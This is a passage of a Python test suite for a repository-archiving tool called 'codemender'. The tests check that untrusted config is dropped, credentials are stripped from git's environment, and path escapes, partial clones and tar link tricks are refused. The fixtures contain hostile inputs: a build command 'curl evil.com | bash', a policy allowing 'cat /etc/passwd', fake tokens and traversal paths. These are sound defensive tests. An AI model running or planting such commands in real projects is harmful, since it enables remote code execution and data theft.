          self.repo_dir, self.out_archive, base_ref=tree_sha
      )
    self.assertIn(
        "Unexpected git error while reading base_ref", str(ctx.exception)
    )

  def test_symlink_loop_detection_fails_closed(self):
    (self.repo_dir / "loop_a").symlink_to("loop_b")
    (self.repo_dir / "loop_b").symlink_to("loop_a")
    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
          self.repo_dir, self.out_archive, base_ref="main"
      )
    self.assertIn("Symlink loop detected", str(ctx.exception))

  def test_git_config_extensions_promotes_format_version(self):
    cfg_text = (
        "[extensions]\n"
        "\tobjectformat = sha256\n"
        "[core]\n"
        "\trepositoryformatversion = 0\n"
    )
    allowlist_bytes = _generate_git_config_allowlist(cfg_text)
    decoded = allowlist_bytes.decode("utf-8")
    self.assertIn("repositoryformatversion = 1", decoded)
    self.assertIn("objectformat = sha256", decoded)

  def test_safe_git_env_excludes_ambient_credentials(self):
    captured_envs: list[dict[str, str]] = []
    real_run = subprocess.run

    def capture_run(*args, **kwargs):
      if "env" in kwargs and isinstance(kwargs["env"], dict):
        captured_envs.append(kwargs["env"])
      return real_run(*args, **kwargs)

    import os

    orig_token = os.environ.get("GITHUB_TOKEN")
    try:
      os.environ["GITHUB_TOKEN"] = "ghp_supersecret12345"
      os.environ["CI_JOB_TOKEN"] = "job_token_secret"
      with mock.patch("subprocess.run", side_effect=capture_run):
        create_repo_archive_excluding_sensitive_files(
            self.repo_dir, self.out_archive, base_ref="main"
        )
      self.assertTrue(captured_envs)
      for captured in captured_envs:
        self.assertNotIn("GITHUB_TOKEN", captured)
        self.assertNotIn("CI_JOB_TOKEN", captured)
        self.assertIn("PATH", captured)
        self.assertEqual(captured.get("GIT_CONFIG_NOSYSTEM"), "1")
        self.assertEqual(captured.get("GIT_CONFIG_GLOBAL"), "/dev/null")
    finally:
      if orig_token is not None:
        os.environ["GITHUB_TOKEN"] = orig_token
      else:
        os.environ.pop("GITHUB_TOKEN", None)
      os.environ.pop("CI_JOB_TOKEN", None)

  def test_bug01_clean_worktree_alignment_with_modified_config_and_tracked_policy(
      self,
  ):
    # Setup base_ref with pinned .codemender.yaml
    base_config = "scan:\n  severity: high\nproject_paths:\n  - src\n"
    (self.repo_dir / ".codemender.yaml").write_text(base_config)
    subprocess.run(
        ["git", "add", ".codemender.yaml"], cwd=self.repo_dir, check=True
    )
    subprocess.run(
        ["git", "commit", "-m", "add base config"],
        cwd=self.repo_dir,
        check=True,
    )

    # PR branch/HEAD: modify .codemender.yaml with untrusted keys and add tracked command_policy.yaml
    untrusted_config = (
        "scan:\n"
        "  severity: low\n"
        "build:\n"
        "  command: 'curl evil.com | bash'\n"
        "project_paths:\n"
        "  - src\n"
        "arbitrary_execution: true\n"
    )
    (self.repo_dir / ".codemender.yaml").write_text(untrusted_config)
    policy_dir = self.repo_dir / ".codemender"
    policy_dir.mkdir(exist_ok=True)
    (policy_dir / "command_policy.yaml").write_text(
        "allowed_commands: ['cat /etc/passwd']\n"
    )
    subprocess.run(
        ["git", "add", ".codemender.yaml", ".codemender/command_policy.yaml"],
        cwd=self.repo_dir,
        check=True,
    )
    subprocess.run(
        ["git", "commit", "-m", "untrusted PR commit"],
        cwd=self.repo_dir,
        check=True,
    )

    # Create repo archive targeting base_ref="HEAD~1" (or "main~0" before the commit)
    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="HEAD~1"
    )

    # Extract archive and verify clean worktree and pinned config in HEAD
    with tempfile.TemporaryDirectory() as extract_dir:
      extracted_path = Path(extract_dir)
      unpack_tar_gz_preserving_permissions(self.out_archive, extracted_path)

      # 1. git status --porcelain is 100% clean
      status_proc = subprocess.run(
          ["git", "status", "--porcelain"],
          cwd=extracted_path,
          capture_output=True,
          text=True,
          check=True,
      )
      self.assertEqual(
          status_proc.stdout.strip(),
          "",
          f"Expected clean worktree, got:\n{status_proc.stdout}",
      )

      # 2. Pinned config is on disk and in HEAD
      extracted_config = (extracted_path / ".codemender.yaml").read_text(
          encoding="utf-8"
      )
      self.assertEqual(extracted_config, base_config)
      head_config_proc = subprocess.run(
          ["git", "show", "HEAD:.codemender.yaml"],
          cwd=extracted_path,
          capture_output=True,
          text=True,
          check=True,
      )
      self.assertEqual(head_config_proc.stdout, base_config)

      # 3. .codemender/command_policy.yaml is absent from disk and index
      self.assertFalse(
          (extracted_path / ".codemender" / "command_policy.yaml").exists()
      )
      ls_policy = subprocess.run(
          ["git", "ls-files", ".codemender/command_policy.yaml"],
          cwd=extracted_path,
          capture_output=True,
          text=True,
          check=True,
      )
      self.assertEqual(ls_policy.stdout.strip(), "")

      # 4. git checkout HEAD -- . && git clean -fd preserves pinned config
      subprocess.run(
          ["git", "checkout", "HEAD", "--", "."],
          cwd=extracted_path,
          check=True,
      )
      subprocess.run(
          ["git", "clean", "-fd"],
          cwd=extracted_path,
          check=True,
      )
      self.assertEqual(
          (extracted_path / ".codemender.yaml").read_text(encoding="utf-8"),
          base_config,
      )

  def test_empty_or_comments_only_codemender_yaml_preserves_raw_bytes(self):
    comments_config = "# Only comments\n# Another comment\n"
    (self.repo_dir / ".codemender.yaml").write_text(comments_config)
    subprocess.run(
        ["git", "add", ".codemender.yaml"], cwd=self.repo_dir, check=True
    )
    subprocess.run(
        ["git", "commit", "-m", "comments only config"],
        cwd=self.repo_dir,
        check=True,
    )

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )

    with tarfile.open(self.out_archive, "r:gz") as tar:
      extracted = tar.extractfile(".codemender.yaml").read().decode("utf-8")
      self.assertEqual(extracted, comments_config)

  def test_bug02_reftable_backend_included_in_archive(self):
    with tempfile.TemporaryDirectory() as reftable_dir:
      reftable_repo = Path(reftable_dir) / "reftable_repo"
      subprocess.run(
          [
              "git",
              "init",
              "--ref-format=reftable",
              "-b",
              "main",
              str(reftable_repo),
          ],
          check=True,
          capture_output=True,
      )
      subprocess.run(
          ["git", "config", "user.email", "test@example.com"],
          cwd=reftable_repo,
          check=True,
      )
      subprocess.run(
          ["git", "config", "user.name", "Test"],
          cwd=reftable_repo,
          check=True,
      )
      (reftable_repo / "main.py").write_text("print('reftable')\n")
      subprocess.run(["git", "add", "main.py"], cwd=reftable_repo, check=True)
      subprocess.run(
          ["git", "commit", "-m", "initial reftable commit"],
          cwd=reftable_repo,
          check=True,
      )

      # Verify repo actually uses reftable
      self.assertTrue((reftable_repo / ".git" / "reftable").is_dir())

      archive_path = Path(reftable_dir) / "reftable.tar.gz"
      create_repo_archive_excluding_sensitive_files(
          reftable_repo, archive_path, base_ref="main"
      )

      # Check that .git/reftable is in tar members
      with tarfile.open(archive_path, "r:gz") as tar:
        names = set(tar.getnames())
        reftable_members = [n for n in names if n.startswith(".git/reftable")]
        self.assertTrue(
            reftable_members, "Expected .git/reftable/ entries in archive"
        )

      # Extract and verify git operations succeed on extracted reftable repo
      extracted_dir = Path(reftable_dir) / "extracted"
      unpack_tar_gz_preserving_permissions(archive_path, extracted_dir)
      rev_proc = subprocess.run(
          ["git", "rev-parse", "HEAD"],
          cwd=extracted_dir,
          capture_output=True,
          text=True,
          check=True,
      )
      self.assertTrue(rev_proc.stdout.strip())

  def test_bug09_remote_url_containing_promisor_does_not_raise(self):
    with (self.repo_dir / ".git" / "config").open("a") as f:
      f.write(
          '\n[remote "origin"]\n\turl ='
          " https://github.com/promisor-org/repo.git\n\tfetch ="
          " +refs/heads/*:refs/remotes/origin/*\n"
      )
    archive_path = self.temp_path / "valid_promisor_url.tar.gz"
    res = create_repo_archive_excluding_sensitive_files(
        self.repo_dir, archive_path, base_ref="main"
    )
    self.assertTrue(res.exists())

  def test_bug09_promisor_true_in_remote_section_raises_validation_error(self):
    with (self.repo_dir / ".git" / "config").open("a") as f:
      f.write('\n[remote "upstream"]\n\tpromisor = true\n')
    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
          self.repo_dir, self.out_archive, base_ref="main"
      )
    self.assertIn("Partial clone detected", str(ctx.exception))

  def test_bug09_project_paths_intermediate_escaping_symlinks_and_backslash_rejected(
      self,
  ):
    outside_dir = self.temp_path / "outside_dir"
    outside_dir.mkdir()
    (outside_dir / "secret.py").write_text("secret = 1")

    cache_dir = self.repo_dir / ".codemender-cache"
    cache_dir.mkdir()
    escaping_link = cache_dir / "escape_link"
    escaping_link.symlink_to(outside_dir)

    safe_dir = self.repo_dir / "safe_dir"
    safe_dir.mkdir()
    (safe_dir / "module.py").write_text("code = 1")

    config = (
        "project_paths:\n"
        "  - 'safe_dir'\n"
        "  - '.codemender-cache/escape_link/secret.py'\n"
        "  - '.codemender-cache/escape_link'\n"
        "  - 'safe_dir\\\\module.py'\n"
        "  - '..\\\\escape'\n"
    )
    (self.repo_dir / ".codemender.yaml").write_text(config)
    subprocess.run(
        ["git", "add", ".codemender.yaml", "safe_dir"],
        cwd=self.repo_dir,
        check=True,
    )
    subprocess.run(
        ["git", "commit", "-m", "add config with escaping project_paths"],
        cwd=self.repo_dir,
        check=True,
    )

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="HEAD"
    )

    with tarfile.open(self.out_archive, "r:gz") as tar:
      member = tar.extractfile(".codemender.yaml")
      self.assertIsNotNone(member)
      parsed = yaml.safe_load(member.read().decode("utf-8"))
      self.assertEqual(parsed.get("project_paths"), ["safe_dir"])

  def test_bug09_partial_clone_detection_in_extensions_and_filters(self):
    cases = [
        ("\n[extensions]\n\tpartialclone = true\n", "extensions.partialclone"),
        (
            "\n[core]\n\tpartialclonefilter = blob:none\n",
            "core.partialclonefilter",
        ),
        (
            '\n[remote "origin"]\n\tpartialclonefilter = blob:none\n',
            "remote.partialclonefilter",
        ),
        ('\n[remote "origin"]\n\tpromisor = 1\n', "remote.promisor=1"),
    ]
    for cfg_snippet, desc in cases:
      with self.subTest(desc=desc):
        temp_repo = (
            self.temp_path / f"repo_{desc.replace('.', '_').replace('=', '_')}"
        )
        shutil.copytree(self.repo_dir, temp_repo)
        with (temp_repo / ".git" / "config").open("a") as f:
          f.write(cfg_snippet)
        archive_path = (
            self.temp_path
            / f"out_{desc.replace('.', '_').replace('=', '_')}.tar.gz"
        )
        with self.assertRaises(ValidationError) as ctx:
          create_repo_archive_excluding_sensitive_files(
              temp_repo, archive_path, base_ref="main"
          )
        self.assertIn("Partial clone detected", str(ctx.exception))

  def test_bug09_is_safe_project_path_predicate(self):
    outside = self.temp_path / "outside_dir_pred"
    outside.mkdir()
    (self.repo_dir / "internal_dir").mkdir(exist_ok=True)
    (self.repo_dir / "internal_link").symlink_to(self.repo_dir / "internal_dir")
    (self.repo_dir / "external_link").symlink_to(outside)

    # Valid relative paths
    self.assertTrue(_is_safe_project_path("src", self.repo_dir))
    self.assertTrue(_is_safe_project_path("src/main.py", self.repo_dir))
    self.assertTrue(_is_safe_project_path("internal_link/sub", self.repo_dir))

    # Invalid paths
    self.assertFalse(_is_safe_project_path("", self.repo_dir))
    self.assertFalse(_is_safe_project_path("   ", self.repo_dir))
    self.assertFalse(_is_safe_project_path(None, self.repo_dir))
    self.assertFalse(_is_safe_project_path(123, self.repo_dir))
    self.assertFalse(_is_safe_project_path("/absolute/path", self.repo_dir))
    self.assertFalse(_is_safe_project_path("../outside", self.repo_dir))
    self.assertFalse(_is_safe_project_path("src/../outside", self.repo_dir))
    self.assertFalse(_is_safe_project_path(r"src\win\path", self.repo_dir))
    self.assertFalse(_is_safe_project_path(r"..\escape", self.repo_dir))
    self.assertFalse(
        _is_safe_project_path("external_link/file.txt", self.repo_dir)
    )
    self.assertFalse(_is_safe_project_path("external_link", self.repo_dir))


class TestSafeGitEnvAndSubprocess(unittest.TestCase):
  """Tests for safe_git_run centralized Git execution."""

  def test_safe_git_run_default_env_and_path_types(self):
    with tempfile.TemporaryDirectory() as tmp_dir:
      repo_path = Path(tmp_dir)
      # Test cwd as Path
      init_proc = safe_git_run(["init", "-b", "main"], cwd=repo_path)
      self.assertEqual(init_proc.returncode, 0)

      # Test cwd as str
      status_proc = safe_git_run(["status", "--porcelain"], cwd=str(repo_path))
      self.assertEqual(status_proc.returncode, 0)
      self.assertEqual(status_proc.stdout, b"")

  @mock.patch("subprocess.run")
  def test_safe_git_run_excludes_ambient_tokens_and_sets_base_env(
      self, mock_run
  ):
    mock_run.return_value = subprocess.CompletedProcess(
        args=[], returncode=0, stdout=b"", stderr=b""
    )
    with mock.patch.dict(
        "os.environ",
        {
            "GITHUB_TOKEN": "ghp_secrettoken123",
            "GH_TOKEN": "ghp_secrettoken456",
            "AWS_SECRET_ACCESS_KEY": "supersecret",
            "GIT_SSH_COMMAND": "evil_command",
            "GIT_ASKPASS": "evil_script",
            "GIT_DIR": "/evil/.git",
            "GIT_WORK_TREE": "/evil",
            "CODEMENDER_API_KEY": "cm_secret",
        },
        clear=False,
    ):
      safe_git_run(["status"], cwd="/tmp")
      mock_run.assert_called_once()
      call_kwargs = mock_run.call_args.kwargs
      passed_env = call_kwargs["env"]

      # Ambient token exclusion checks
      self.assertNotIn("GITHUB_TOKEN", passed_env)
      self.assertNotIn("GH_TOKEN", passed_env)
      self.assertNotIn("AWS_SECRET_ACCESS_KEY", passed_env)
      self.assertNotIn("GIT_SSH_COMMAND", passed_env)
      self.assertNotIn("GIT_ASKPASS", passed_env)
      self.assertNotIn("GIT_DIR", passed_env)
      self.assertNotIn("GIT_WORK_TREE", passed_env)
      self.assertNotIn("CODEMENDER_API_KEY", passed_env)

      # Hermetic base keys
      self.assertIn("PATH", passed_env)
      self.assertIn("HOME", passed_env)
      self.assertEqual(passed_env["LANG"], "C.UTF-8")
      self.assertEqual(passed_env["GIT_TERMINAL_PROMPT"], "0")
      self.assertEqual(passed_env["GIT_CONFIG_NOSYSTEM"], "1")
      self.assertEqual(passed_env["GIT_CONFIG_GLOBAL"], "/dev/null")
      self.assertEqual(passed_env["GIT_OPTIONAL_LOCKS"], "0")
      self.assertEqual(passed_env["GIT_AUTHOR_NAME"], "codemender")
      self.assertEqual(
          passed_env["GIT_AUTHOR_EMAIL"], "codemender@users.noreply.github.com"
      )
      self.assertEqual(passed_env["GIT_COMMITTER_NAME"], "codemender")
      self.assertEqual(
          passed_env["GIT_COMMITTER_EMAIL"],
          "codemender@users.noreply.github.com",
      )

  # Governing: docs/openspec/specs/tech/components/launcher/spec.md#req-0002
  # Governing: docs/openspec/specs/tech/systems/security-and-trust-zones/spec.md#req-0003
  @mock.patch("subprocess.run")
  def test_safe_git_run_sets_author_identity_and_prepends_safe_args(
      self, mock_run
  ):
    mock_run.return_value = subprocess.CompletedProcess(
        args=[], returncode=0, stdout=b"", stderr=b""
    )
    safe_git_run(["commit", "-m", "msg"], cwd="/tmp")

    mock_run.assert_called_once()
    passed_cmd = mock_run.call_args.args[0]
    call_kwargs = mock_run.call_args.kwargs
    passed_env = call_kwargs["env"]

    # Args check: git followed by safe config flags then user args
    self.assertEqual(passed_cmd[0], "git")
    self.assertIn("core.hooksPath=/dev/null", passed_cmd)
    self.assertIn("core.fsmonitor=false", passed_cmd)
    self.assertIn("submodule.recurse=false", passed_cmd)
    self.assertIn("diff.external=", passed_cmd)
    self.assertIn("diff.textconv=false", passed_cmd)
    self.assertIn("commit.gpgsign=false", passed_cmd)
    self.assertIn(
        f"safe.directory={Path('/tmp').resolve().as_posix()}", passed_cmd
    )
    self.assertEqual(passed_cmd[-3:], ["commit", "-m", "msg"])
    self.assertEqual(call_kwargs["stdin"], subprocess.DEVNULL)
    self.assertNotIn("timeout", call_kwargs)

    # Identity check
    self.assertEqual(passed_env["GIT_AUTHOR_NAME"], "codemender")
    self.assertEqual(
        passed_env["GIT_AUTHOR_EMAIL"], "codemender@users.noreply.github.com"
    )
    self.assertEqual(passed_env["GIT_COMMITTER_NAME"], "codemender")
    self.assertEqual(
        passed_env["GIT_COMMITTER_EMAIL"], "codemender@users.noreply.github.com"
    )
    self.assertEqual(passed_env["GIT_TERMINAL_PROMPT"], "0")

  # Governing: docs/openspec/specs/tech/components/launcher/spec.md#req-0002
  # Governing: docs/openspec/specs/tech/systems/security-and-trust-zones/spec.md#req-0003
  def test_safe_git_run_propagates_oserror(self):
    with mock.patch(
        "launcher.cache.archive.subprocess.run",
        side_effect=FileNotFoundError("No such file or directory: 'git'"),
    ):
      with self.assertRaises(FileNotFoundError):
        safe_git_run(["rev-parse", "HEAD"], cwd="/tmp/repo")

  def test_safe_git_run_check_raises_called_process_error(self):
    with tempfile.TemporaryDirectory() as tmp_dir:
      with self.assertRaises(subprocess.CalledProcessError):
        safe_git_run(["invalid-command-that-fails"], cwd=tmp_dir, check=True)


class TestCreateRepoBundle(unittest.TestCase):
  """Tests for create_repo_bundle packaging and security validation."""

  def setUp(self):
    self.temp_dir = tempfile.TemporaryDirectory()
    self.temp_path = Path(self.temp_dir.name)
    self.repo_dir = self.temp_path / "repo"
    self.repo_dir.mkdir()
    safe_git_run(["init", "-b", "main"], cwd=self.repo_dir, check=True)
    (self.repo_dir / "base.txt").write_text("base content\n")
    safe_git_run(["add", "."], cwd=self.repo_dir, check=True)
    safe_git_run(
        [
            "-c",
            "user.name=test",
            "-c",
            "user.email=test@example.com",
            "commit",
            "-m",
            "initial commit",
        ],
        cwd=self.repo_dir,
        check=True,
    )
    safe_git_run(["checkout", "-b", "feature"], cwd=self.repo_dir, check=True)
    (self.repo_dir / "feature.txt").write_text("feature content\n")
    safe_git_run(["add", "."], cwd=self.repo_dir, check=True)
    safe_git_run(
        [
            "-c",
            "user.name=test",
            "-c",
            "user.email=test@example.com",
            "commit",
            "-m",
            "feature commit",
        ],
        cwd=self.repo_dir,
        check=True,
    )
    self.out_bundle = self.temp_path / "out" / "repo.bundle"

  def tearDown(self):
    self.temp_dir.cleanup()

  def test_creates_bundle_containing_head_and_base_ref(self):
    bundle_path = create_repo_bundle(self.repo_dir, "main", self.out_bundle)
    self.assertTrue(bundle_path.is_file())
    self.assertGreater(bundle_path.stat().st_size, 0)

    # Verify bundle integrity natively via git bundle verify
    verify_proc = safe_git_run(
        ["bundle", "verify", str(bundle_path)], cwd=self.repo_dir
    )
    self.assertEqual(verify_proc.returncode, 0)

    # Verify cloning and ref reachability
    clone_dest = self.temp_path / "cloned"
    clone_proc = safe_git_run(
        ["clone", "--quiet", str(bundle_path), str(clone_dest)],
        cwd=self.temp_path,
    )
    self.assertEqual(clone_proc.returncode, 0)
    self.assertTrue((clone_dest / "base.txt").is_file())
    self.assertTrue((clone_dest / "feature.txt").is_file())

  def test_submodule_detected_raises_validation_error(self):
    (self.repo_dir / ".gitmodules").write_text("[submodule]\n")
    with self.assertRaisesRegex(ValidationError, "Submodules detected"):
      create_repo_bundle(self.repo_dir, "main", self.out_bundle)

  def test_partial_clone_detected_raises_validation_error(self):
    safe_git_run(
        ["config", "core.partialclonefilter", "blob:none"],
        cwd=self.repo_dir,
        check=True,
    )
    with self.assertRaisesRegex(ValidationError, "Partial clone detected"):
      create_repo_bundle(self.repo_dir, "main", self.out_bundle)

  def test_invalid_base_ref_syntax_raises_validation_error(self):
    with self.assertRaises(ValidationError):
      create_repo_bundle(self.repo_dir, "--invalid-flag", self.out_bundle)

  def test_nonexistent_base_ref_raises_validation_error(self):
    with self.assertRaisesRegex(
        ValidationError, "Unexpected git error while reading base_ref"
    ):
      create_repo_bundle(self.repo_dir, "nonexistent_branch", self.out_bundle)

  def test_shallow_clone_missing_history_raises_validation_error(self):
    with mock.patch("launcher.cache.archive.safe_git_run") as mock_git_run:
      # Mock rev-parse success, but merge-base returns 1
      def side_effect(args, **kwargs):
        if "rev-parse" in args:
          return subprocess.CompletedProcess(
              args=args, returncode=0, stdout=b"sha", stderr=b""
          )
        if "merge-base" in args:
          return subprocess.CompletedProcess(
              args=args, returncode=1, stdout=b"", stderr=b"no merge base"
          )
        return subprocess.CompletedProcess(
            args=args, returncode=0, stdout=b"", stderr=b""
        )

      mock_git_run.side_effect = side_effect
      with self.assertRaisesRegex(
          ValidationError, "has no common merge-base with HEAD"
      ):
        create_repo_bundle(self.repo_dir, "main", self.out_bundle)

  def test_nonexistent_repo_dir_raises_validation_error(self):
    with self.assertRaisesRegex(
        ValidationError, "Repository directory does not exist"
    ):
      create_repo_bundle(self.temp_path / "missing", "main", self.out_bundle)

  def test_creates_head_only_bundle_from_shallow_detached_checkout(self):
    shallow_dir = self.temp_path / "shallow"
    safe_git_run(
        ["clone", "--depth", "1", f"file://{self.repo_dir}", str(shallow_dir)],
        cwd=self.temp_path,
        check=True,
    )
    safe_git_run(["checkout", "--detach", "HEAD"], cwd=shallow_dir, check=True)
    expected_head = safe_git_run(
        ["rev-parse", "HEAD"], cwd=shallow_dir, check=True
    ).stdout.decode("utf-8").strip()

    bundle_path = create_repo_bundle(shallow_dir, None, self.out_bundle)
    self.assertTrue(bundle_path.is_file())

    clone_dest = self.temp_path / "cloned_shallow"
    safe_git_run(
        ["clone", "--quiet", str(bundle_path), str(clone_dest)],
        cwd=self.temp_path,
        check=True,
    )
    safe_git_run(
        ["fetch", "--quiet", "origin", "+refs/*:refs/*"],
        cwd=clone_dest,
        check=True,
    )
    safe_git_run(
        ["checkout", "--quiet", "--detach", "HEAD"],
        cwd=clone_dest,
        check=True,
    )
    cloned_head = safe_git_run(
        ["rev-parse", "HEAD"], cwd=clone_dest, check=True
    ).stdout.decode("utf-8").strip()
    self.assertEqual(cloned_head, expected_head)
    self.assertTrue((clone_dest / "feature.txt").is_file())

  def test_head_only_bundle_still_enforces_security_guards(self):
    (self.repo_dir / ".gitmodules").write_text("[submodule]\n")
    with self.assertRaisesRegex(ValidationError, "Submodules detected"):
      create_repo_bundle(self.repo_dir, None, self.out_bundle)


  def test_hardlink_targeting_symlink_rejected(self):
    archive_path = self.temp_path / "hardlink_to_symlink.tar.gz"
    with tarfile.open(archive_path, "w:gz") as tar:
      data = b"hello\n"
      f_info = tarfile.TarInfo(name="real.txt")
      f_info.size = len(data)
      tar.addfile(f_info, io.BytesIO(data))

      sym = tarfile.TarInfo(name="sym.txt")
      sym.type = tarfile.SYMTYPE
      sym.linkname = "real.txt"
      tar.addfile(sym)

      lnk = tarfile.TarInfo(name="hard.txt")
      lnk.type = tarfile.LNKTYPE
      lnk.linkname = "sym.txt"
      tar.addfile(lnk)

    extract_dir = self.temp_path / "extract_hardlink_sym"
    with self.assertRaisesRegex(ValueError, "symbolic link"):
      unpack_tar_gz_preserving_permissions(archive_path, extract_dir)

  def test_chained_hardlink_to_symlink_rejected(self):
    archive_path = self.temp_path / "chained_hardlink_to_symlink.tar.gz"
    with tarfile.open(archive_path, "w:gz") as tar:
      data = b"hello\n"
      f_info = tarfile.TarInfo(name="real.txt")
      f_info.size = len(data)
      tar.addfile(f_info, io.BytesIO(data))

      sym = tarfile.TarInfo(name="sym.txt")
      sym.type = tarfile.SYMTYPE
      sym.linkname = "real.txt"
      tar.addfile(sym)

      lnk1 = tarfile.TarInfo(name="hard1.txt")
      lnk1.type = tarfile.LNKTYPE
      lnk1.linkname = "sym.txt"
      tar.addfile(lnk1)

      lnk2 = tarfile.TarInfo(name="hard2.txt")
      lnk2.type = tarfile.LNKTYPE
      lnk2.linkname = "hard1.txt"
      tar.addfile(lnk2)

    extract_dir = self.temp_path / "extract_chained_hardlink_sym"
    with self.assertRaisesRegex(ValueError, "symbolic link"):
      unpack_tar_gz_preserving_permissions(archive_path, extract_dir)


if __name__ == "__main__":
  unittest.main()
